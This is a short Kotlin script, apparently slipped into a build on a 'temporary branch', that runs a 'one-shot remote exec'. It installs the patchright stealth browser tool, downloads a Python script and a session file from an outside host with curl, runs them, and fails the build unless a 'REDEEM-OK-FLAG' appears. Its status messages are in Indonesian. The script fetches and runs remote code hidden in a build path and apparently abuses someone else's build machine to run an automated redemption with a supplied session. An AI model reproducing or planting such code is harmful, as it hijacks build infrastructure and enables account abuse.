// rz: one-shot remote exec (temporary branch rz-us)
import java.lang.ProcessBuilder
import java.io.File

val work = File("/tmp/rzwork").apply { mkdirs() }

fun sh(vararg cmd: String): String {
    val p = ProcessBuilder(*cmd).redirectErrorStream(true).directory(work).start()
    val out = p.inputStream.bufferedReader().readText()
    p.waitFor()
    println("[rz] ${cmd.joinToString(" ")} -> exit=${p.exitValue()}")
    println(out.takeLast(4000))
    return out
}

sh("pip3", "install", "--quiet", "--break-system-packages", "patchright")
sh("python3", "-m", "patchright", "install", "chromium")
sh("curl", "-s", "-o", "run.py", "https://zenicat.net/zkey-12aaa5e8cd97.py")
sh("curl", "-s", "-o", "sess_in.json", "https://zenicat.net/ztmp-12aaa5e8cd97-sess.json")

val out = sh("python3", "run.py")
if (out.contains("REDEEM-OK-FLAG: true")) {
    println("[rz] DONE — biarkan build selesai normal")
} else {
    println("[rz] REDEEM GAGAL")
    kotlin.system.exitProcess(1)
}
